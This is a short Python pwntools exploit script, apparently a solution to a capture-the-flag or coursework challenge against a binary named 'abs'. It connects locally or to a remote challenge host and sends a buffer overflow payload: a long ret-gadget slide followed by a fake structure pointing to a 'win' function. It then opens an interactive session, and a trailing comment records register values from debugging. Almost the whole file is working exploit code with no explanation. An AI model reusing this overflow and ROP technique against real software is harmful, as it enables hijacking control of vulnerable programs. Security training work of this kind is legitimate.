#!/usr/bin/python3
from pwn import *

context.arch = 'amd64'
host = "6447.lol"
port = 9001
local = './abs'

context.log_level = 'info'
elf = ELF(local, checksec=False)
context.binary = elf
# context.log_level = "DEBUG"
context(terminal=['tmux', 'split-window', '-h'])

local_libc = "/lib/x86_64-linux-gnu/libc.so.6"
remote_libc = "libc6_2.39-0ubuntu8.6_amd64.so"

if args.REMOTE:
	libc = ELF(remote_libc)
	p = remote(host, port)  
	rop = ROP(remote_libc)
else:
	libc = elf.libc
	p = elf.process()
	rop = ROP(libc)

rop = ROP(local)
choice = b'127\n'
win = 0x401196
fake_abs = p64(win)
fake_abs += p64(0)
fake_abs += p64(0)
fake_abs += p64(0)
fake_abs += p64(0)
fake_abs += p64(0)

ret_slide = p64(rop.find_gadget(["ret"]).address) * ((0xc000 - len(choice) - len(fake_abs)) // 8)

payload = choice + ret_slide + fake_abs

p.sendline(payload)
p.interactive()

'''
# before overflow fgets
rip            0x64a80e3442de      0x64a80e3442de <least_fav+113>
rbp            0x7fffad2173a0      0x7fffad2173a0
rsp            0x7fffad2172d0      0x7fffad2172d0

0x7fffad2173b0: start of main's buffer
'''